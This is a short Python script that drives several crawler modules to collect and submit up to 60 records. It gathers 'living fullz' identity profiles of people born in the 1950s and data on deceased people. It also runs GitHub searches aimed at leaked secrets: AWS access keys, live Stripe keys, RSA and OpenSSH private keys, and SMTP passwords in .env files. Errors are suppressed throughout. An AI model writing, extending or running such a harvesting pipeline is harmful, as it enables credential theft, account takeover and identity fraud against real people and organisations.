#!/usr/bin/env python3
"""Delta quick-win backup collectors (cap 60 records)."""
import os, sys, json, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import common as c
import submit
import crawl_giveaways
import crawl_living
import crawl_dead
import crawl_telegram
import crawl_github

def collect(worker="delta", cap=60, cache_dir=None):
    added = 0
    # 1) living fullz from 1950s Wikidata
    try:
        recs = crawl_living.collect_living(worker, 1950, limit=20)
        added += crawl_living.submit_records(worker, recs, limit=min(20, cap - added))
    except Exception:
        pass
    # 2) giveaways
    if added < cap:
        try:
            recs = crawl_giveaways.collect_giveaways(worker, "delta", limit=20, cache_dir=cache_dir)
            added += crawl_giveaways.submit_giveaways(worker, recs, limit=min(20, cap - added))
        except Exception:
            pass
    # 3) high-value secrets/creds via github queries
    if added < cap:
        try:
            qs = ["AKIA", "sk_live_", "BEGIN RSA PRIVATE KEY", "BEGIN OPENSSH PRIVATE KEY", "SMTP_PASS filename:.env"]
            recs = crawl_github.collect(worker, limit=20, state={}, cache_dir=cache_dir, query_subset=qs)
            added += crawl_github.submit_records(worker, recs, limit=min(20, cap - added))
        except Exception:
            pass
    # 4) deceased
    if added < cap:
        try:
            recs = crawl_dead.collect_deceased(worker, limit=20)
            added += crawl_dead.submit_records(worker, recs, limit=min(20, cap - added))
        except Exception:
            pass
    return added

if __name__ == "__main__":
    print(json.dumps({"added": collect()}))
